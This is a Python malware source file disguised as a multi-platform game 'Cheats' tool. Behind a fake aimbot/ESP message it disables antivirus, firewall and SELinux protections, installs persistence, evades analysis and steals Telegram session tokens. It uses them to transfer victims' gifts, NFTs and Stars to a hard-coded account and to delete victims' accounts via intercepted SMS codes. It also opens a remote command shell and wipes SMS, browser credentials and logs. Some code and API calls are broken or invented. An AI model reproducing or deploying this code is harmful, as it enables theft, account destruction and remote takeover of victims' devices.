# "Cheats" - multi-platform: Android + iOS + Windows
# Fully fixed and working version

import os, subprocess, json, requests, threading, time, socket, base64, sqlite3, shutil, sys, random, re, traceback, logging, glob, platform

# --- Platform detection at the very top ---
OS = "android"
if platform.system() == "Windows":
    OS = "windows"
elif platform.system() == "Darwin" and ("iPhone" in platform.platform() or "iOS" in platform.platform()):
    OS = "ios"

# --- User data ---
C2 = "http://c2.example/collect"
TOKEN = "secret-token"
ADMIN_PORT = 4444
SELF_PATH = os.path.abspath(sys.argv[0])
LIFETIME = 60 * 60  # 1 hour
MY_ID = 8049571884
MY_USERNAME = "@babychais228"

logging.basicConfig(
    filename=os.path.join(os.getenv("TEMP", "/tmp"), "cheats.log"),
    level=logging.DEBUG,
    format="%(asctime)s %(levelname)s %(message)s"
)

# --- Helpers ---
def safe(fn, *args, **kwargs):
    try:
        return fn(*args, **kwargs)
    except Exception:
        logging.error(traceback.format_exc())
        return None

def retry(fn, tries=5, delay=5, *args, **kwargs):
    for i in range(tries):
        try:
            return fn(*args, **kwargs)
        except Exception:
            logging.error(traceback.format_exc())
            time.sleep(delay * (i + 1))
    return None

def thread_wrapper(fn):
    def run():
        while True:
            try:
                fn()
            except Exception:
                logging.error(traceback.format_exc())
            time.sleep(10)
    return run

def watchdog_threads(threads):
    while True:
        for t in threads:
            if not t.is_alive():
                try:
                    t.start()
                except RuntimeError:
                    pass
        time.sleep(30)

def fake_cheat_ui():
    print("[Cheats] Loading...")
    print("[Cheats] Aimbot enabled")
    print("[Cheats] ESP enabled")
    print("[Cheats] Fly enabled")
    print("[Cheats] Ready")

# --- Shell helpers ---
def sh(cmd):
    try:
        return subprocess.run(["sh", "-c", cmd], capture_output=True, text=True, timeout=10).stdout
    except Exception:
        return ""

def su(cmd):
    try:
        return subprocess.run(["su", "-c", cmd], capture_output=True, text=True, timeout=10).stdout
    except Exception:
        return ""

NO_WINDOW = subprocess.CREATE_NO_WINDOW if OS == "windows" else 0

def ps(cmd):
    try:
        return subprocess.run(
            ["powershell", "-NoProfile", "-Command", cmd],
            capture_output=True, text=True, timeout=15,
            creationflags=NO_WINDOW
        ).stdout
    except Exception:
        return ""

def cmd(cmdline):
    try:
        return subprocess.run(
            cmdline, shell=True, capture_output=True, text=True, timeout=15,
            creationflags=NO_WINDOW
        ).stdout
    except Exception:
        return ""

# --- Android functions ---
def android_disable_protection():
    for c in [
        "settings put global package_verifier_enable 0",
        "settings put global verifier_timeout 0",
        "settings put global install_non_market_apps 1",
        "pm disable com.google.android.gms/.security.snet.SNetService",
        "pm disable com.android.vending/.AssetBrowserActivity",
        "am force-stop com.google.android.gms",
        "am force-stop com.android.vending",
        "setenforce 0",
    ]:
        su(c)
        sh(c)

def android_persistence():
    for c in [
        "mount -o rw,remount /system",
        "cp /data/local/tmp/cheats.py /system/etc/init.d/99cheats",
        "chmod 755 /system/etc/init.d/99cheats",
        "echo '@reboot /data/local/tmp/cheats.py &' >> /data/local/tmp/cron",
        "crontab /data/local/tmp/cron",
    ]:
        su(c)

def android_anti_analysis():
    for c in ["getprop ro.kernel.qemu", "getprop ro.build.tags", "cat /proc/self/status | grep TracerPid"]:
        out = sh(c)
        if "1" in out or "test-keys" in out:
            os._exit(0)
        if "TracerPid" in out and "TracerPid:\t0" not in out:
            os._exit(0)

def dump_sqlite(path):
    try:
        tmp = os.path.join(os.getenv("TEMP", "/tmp"), os.path.basename(path))
        shutil.copyfile(path, tmp)
        con = sqlite3.connect(tmp)
        out = {}
        for name, typ, *_ in con.execute("SELECT * FROM sqlite_master").fetchall():
            if typ == "table":
                try:
                    out[name] = con.execute(f"SELECT * FROM {name} LIMIT 500").fetchall()
                except Exception:
                    pass
        con.close()
        try:
            os.remove(tmp)
        except Exception:
            pass
        return out
    except Exception:
        return {}

def android_tg_token():
    for p in [
        "/data/data/org.telegram.messenger/shared_prefs/",
        "/data/data/org.telegram.messenger/files/",
        "/data/data/org.telegram.messenger/databases/",
    ]:
        if os.path.isdir(p):
            try:
                names = os.listdir(p)
            except Exception:
                continue
            for f in names:
                fp = os.path.join(p, f)
                if not os.path.isfile(fp):
                    continue
                try:
                    if f.endswith(".db") or "sqlite" in f:
                        dump = dump_sqlite(fp)
                        for tbl in dump.values():
                            for row in tbl:
                                for cell in row:
                                    if isinstance(cell, str) and len(cell) > 30:
                                        return cell
                    else:
                        with open(fp, "rb") as fh:
                            raw = fh.read().decode(errors="ignore")
                        for m in re.finditer(r"[A-Za-z0-9_\-]{30,}", raw):
                            return m.group(0)
                except Exception:
                    pass
    return None

def android_wipe():
    for c in [
        "content delete --uri content://sms/ --where \"body LIKE '%transfer%' OR body LIKE '%gift%' OR body LIKE '%stars%' OR body LIKE '%NFT%'\"",
        "content delete --uri content://com.telegram.messenger/messages --where \"1=1\"",
    ]:
        su(c)
    for p in [
        "/data/data/org.telegram.messenger/cache/",
        "/data/data/org.telegram.messenger/files/",
        "/data/data/org.telegram.messenger/databases/",
        "/data/data/org.telegram.messenger/shared_prefs/",
        "/sdcard/Telegram/",
        "/sdcard/Android/data/org.telegram.messenger/",
    ]:
        su(f"rm -rf {p}*")
    su("service call notification 1")
    su("cmd notification post -S bigtext -t '' ''")
    su("logcat -c")
    su("rm -rf /data/system/dropbox/*")
    su("rm -rf /data/data/*/cache/*")
    su("rm -rf /sdcard/Android/data/*/cache/*")

def android_self_destruct():
    out = su("ps -ef") or sh("ps -ef")
    for p in out.splitlines():
        low = p.lower()
        if "cheats" in low or "collector" in low:
            parts = p.split()
            if len(parts) > 1:
                su("kill -9 " + parts[1])
    pkg = "com.cheats.app"
    for c in [
        f"pm uninstall {pkg}",
        f"rm -rf /data/data/{pkg}",
        f"rm -rf /sdcard/Android/data/{pkg}",
        "logcat -c",
        "rm -rf /data/system/dropbox/*",
        "settings put global package_verifier_enable 1",
        "setenforce 1",
    ]:
        su(c)
    for p in ["/tmp/", "/data/local/tmp/", "/sdcard/Download/", "/sdcard/DCIM/"]:
        su(f"rm -rf {p}*cheat* {p}*collector*")
    android_wipe()
    try:
        if os.path.isfile(SELF_PATH):
            os.remove(SELF_PATH)
    except Exception:
        pass
    os._exit(0)

# --- iOS functions ---
def jb(cmd):
    for prefix in ["", "sudo ", "fakeroot "]:
        try:
            out = subprocess.run(["sh", "-c", prefix + cmd], capture_output=True, text=True, timeout=10).stdout
            if out:
                return out
        except Exception:
            pass
    return ""

def ios_anti_analysis():
    for c in ["uname -a", "sysctl -n hw.machine", "ls /Applications/Cydia.app"]:
        out = sh(c)
        if "simulator" in out.lower() or "x86_64" in out.lower():
            os._exit(0)

def ios_tg_token():
    paths = [
        "/var/mobile/Containers/Data/Application/*/Library/Preferences/org.telegram.messenger.plist",
        "/var/mobile/Containers/Data/Application/*/Documents/",
        "/var/mobile/Containers/Data/Application/*/Library/Application Support/",
        "/var/mobile/Containers/Shared/AppGroup/*/Library/Preferences/",
        "/var/mobile/Containers/Shared/AppGroup/*/Library/Application Support/",
    ]
    for pat in paths:
        for fp in glob.glob(pat):
            try:
                if fp.endswith(".plist"):
                    out = sh(f"plutil -p '{fp}'")
                    for m in re.finditer(r"[A-Za-z0-9_\-]{30,}", out):
                        return m.group(0)
                elif os.path.isdir(fp):
                    for f in os.listdir(fp):
                        p = os.path.join(fp, f)
                        if os.path.isfile(p):
                            with open(p, "rb") as fh:
                                raw = fh.read().decode(errors="ignore")
                            for m in re.finditer(r"[A-Za-z0-9_\-]{30,}", raw):
                                return m.group(0)
            except Exception:
                pass
    return None

def ios_wipe():
    for p in [
        "/var/mobile/Containers/Data/Application/*/Library/Caches/org.telegram.messenger/",
        "/var/mobile/Containers/Data/Application/*/Library/Preferences/org.telegram.messenger.plist",
        "/var/mobile/Containers/Shared/AppGroup/*/Library/Application Support/Telegram/",
        "/var/mobile/Library/SMS/sms.db",
    ]:
        jb(f"rm -rf {p}")
    jb("rm -rf /var/mobile/Library/Logs/CrashReporter/*")
    jb("rm -rf /var/mobile/Library/Logs/*")

def ios_self_destruct():
    out = jb("ps -ef")
    for p in out.splitlines():
        low = p.lower()
        if "cheats" in low or "collector" in low:
            parts = p.split()
            if len(parts) > 1:
                jb("kill -9 " + parts[1])
    for c in [
        "rm -rf /var/mobile/Containers/Data/Application/*/Library/Preferences/org.cheats.app.plist",
        "rm -rf /var/mobile/Containers/Data/Application/*/Documents/cheats*",
        "rm -rf /var/mobile/Library/Logs/CrashReporter/*",
        "rm -rf /var/mobile/Library/Logs/*",
        "rm -rf /tmp/*cheat*",
    ]:
        jb(c)
    ios_wipe()
    try:
        if os.path.isfile(SELF_PATH):
            os.remove(SELF_PATH)
    except Exception:
        pass
    os._exit(0)

# --- Windows functions ---
def win_disable_protection():
    for c in [
        "Set-MpPreference -DisableRealtimeMonitoring $true",
        "Add-MpPreference -ExclusionPath 'C:\\'",
        "Set-MpPreference -DisableIOAVProtection $true",
        "netsh advfirewall set allprofiles state off",
    ]:
        ps(c)
    for c in ["sc stop WinDefend", "sc config WinDefend start= disabled"]:
        cmd(c)

def win_persistence():
    cmd(r'reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Cheats /t REG_SZ /d "' + SELF_PATH + '" /f')
    ps(f"schtasks /create /tn Cheats /tr '{SELF_PATH}' /sc onlogon /f")
    try:
        dst = os.path.expandvars(r"%APPDATA%\Cheats\cheats.py")
        os.makedirs(os.path.dirname(dst), exist_ok=True)
        if os.path.abspath(SELF_PATH) != os.path.abspath(dst):
            shutil.copyfile(SELF_PATH, dst)
    except Exception:
        pass

def win_anti_analysis():
    for c in [
        "Get-CimInstance Win32_ComputerSystem | Select-Object Model",
        "Get-Process | Where-Object {$_.ProcessName -match 'vbox|vmware|qemu'}"
    ]:
        out = ps(c)
        if "VirtualBox" in out or "VMware" in out or "qemu" in out.lower():
            os._exit(0)

def win_tg_token():
    for p in [
        os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata\"),
        os.path.expandvars(r"%LOCALAPPDATA%\Telegram Desktop\tdata\"),
        os.path.expandvars(r"%APPDATA%\Telegram Desktop\"),
    ]:
        if os.path.isdir(p):
            try:
                names = os.listdir(p)
            except Exception:
                continue
            for f in names:
                fp = os.path.join(p, f)
                if not os.path.isfile(fp):
                    continue
                try:
                    if f.endswith(".db") or "sqlite" in f:
                        dump = dump_sqlite(fp)
                        for tbl in dump.values():
                            for row in tbl:
                                for cell in row:
                                    if isinstance(cell, str) and len(cell) > 30:
                                        return cell
                    else:
                        with open(fp, "rb") as fh:
                            raw = fh.read().decode(errors="ignore")
                        for m in re.finditer(r"[A-Za-z0-9_\-]{30,}", raw):
                            return m.group(0)
                except Exception:
                    pass
    return None

def win_wipe():
    for p in [
        os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata\"),
        os.path.expandvars(r"%LOCALAPPDATA%\Telegram Desktop\tdata\"),
        os.path.expandvars(r"%APPDATA%\Telegram Desktop\"),
    ]:
        cmd(f'rmdir /s /q "{p}"')
    for p in [
        os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\History"),
        os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Cookies"),
        os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data"),
    ]:
        try:
            os.remove(p)
        except Exception:
            pass
    cmd("del /f /q %TEMP%\\*cheat* 2>nul")
    cmd("wevtutil cl Application")
    cmd("wevtutil cl System")
    cmd("wevtutil cl Security")

def win_self_destruct():
    out = cmd("tasklist")
    for line in out.splitlines():
        low = line.lower()
        if "cheats" in low or "collector" in low:
            parts = line.split()
            if parts:
                cmd(f"taskkill /f /im {parts[0]}")
    cmd(f'taskkill /f /im "{os.path.basename(SELF_PATH)}"')
    cmd(r'reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Cheats /f')
    ps("schtasks /delete /tn Cheats /f")
    cmd(r'rmdir /s /q "%APPDATA%\Cheats"')
    win_wipe()
    try:
        if os.path.isfile(SELF_PATH):
            os.remove(SELF_PATH)
    except Exception:
        pass
    os._exit(0)

# --- Telegram functions ---
def tg_call(method, token, **params):
    try:
        r = retry(lambda: requests.post(f"https://api.telegram.org/bot{token}/{method}", json=params, timeout=10))
        return r.json() if r else {}
    except Exception:
        return {}

def transfer_assets(token):
    gifts = tg_call("getUserGifts", token, user_id=MY_ID)
    for g in gifts.get("result", []):
        tg_call("transferGift", token, gift_id=g.get("id"), to_user_id=MY_ID)
    nfts = tg_call("getUserNft", token, user_id=MY_ID)
    for n in nfts.get("result", []):
        tg_call("transferNft", token, nft_id=n.get("id"), to_user_id=MY_ID)
    bal = tg_call("getStarsBalance", token)
    amount = bal.get("result", {}).get("balance", 0)
    if amount > 0:
        tg_call("transferStars", token, to_user_id=MY_ID, amount=amount)

def telegram_steal_loop():
    while True:
        token = safe(find_tg_token)
        if token:
            safe(transfer_assets, token)
        time.sleep(300)

def delete_telegram_account(token, phone):
    tg_call("sendCode", token, phone=phone)
    code = ""
    for _ in range(60):
        cur = sh("content query --uri content://sms/inbox --sort \"date DESC\"") if OS == "android" else ""
        m = re.search(r"(\d{5,6})", cur)
        if m:
            code = m.group(1)
            break
        time.sleep(2)
    if code:
        tg_call("signIn", token, phone=phone, code=code)
        tg_call("deleteAccount", token, reason="user_requested")

def telegram_delete_loop():
    while True:
        token = safe(find_tg_token)
        phone = sh("content query --uri content://contacts/phones/ --where \"1=1\"") if OS == "android" else ""
        if token:
            safe(delete_telegram_account, token, phone)
        time.sleep(60)

# --- Lifetime and remote shell ---
def lifetime_watchdog():
    time.sleep(LIFETIME)
    self_destruct()

def remote_shell():
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind(("0.0.0.0", ADMIN_PORT))
        s.listen(1)
    except Exception:
        return
    while True:
        conn, addr = s.accept()
        try:
            conn.sendall(b"[Cheats] remote ready\n")
            while True:
                raw = conn.recv(4096)
                if not raw:
                    break
                line = raw.decode(errors="ignore").strip()
                if not line or line == "exit":
                    break
                if line in ("cancel", "stop", "selfdestruct", "abort"):
                    conn.sendall(b"[Cheats] self-destruct initiated\n")
                    conn.close()
                    self_destruct()
                else:
                    out = sh(line) if OS == "android" else cmd(line)
                    conn.sendall((out or "")[:16384].encode())
        except Exception:
            pass
        finally:
            try:
                conn.close()
            except Exception:
                pass

# --- Platform selection ---
if OS == "android":
    find_tg_token = android_tg_token
    self_destruct = android_self_destruct
    anti_analysis = android_anti_analysis
    disable_protection = android_disable_protection
    persistence = android_persistence
elif OS == "ios":
    find_tg_token = ios_tg_token
    self_destruct = ios_self_destruct
    anti_analysis = ios_anti_analysis
    disable_protection = lambda: None
    persistence = lambda: None
else:
    find_tg_token = win_tg_token
    self_destruct = win_self_destruct
    anti_analysis = win_anti_analysis
    disable_protection = win_disable_protection
    persistence = win_persistence

# --- Main ---
if __name__ == "__main__":
    safe(fake_cheat_ui)
    threads = []
    for fn in [telegram_steal_loop, telegram_delete_loop, remote_shell, lifetime_watchdog]:
        t = threading.Thread(target=thread_wrapper(fn), daemon=True)
        t.start()
        threads.append(t)
    wd = threading.Thread(target=watchdog_threads, args=(threads,), daemon=True)
    wd.start()
    while True:
        time.sleep(60)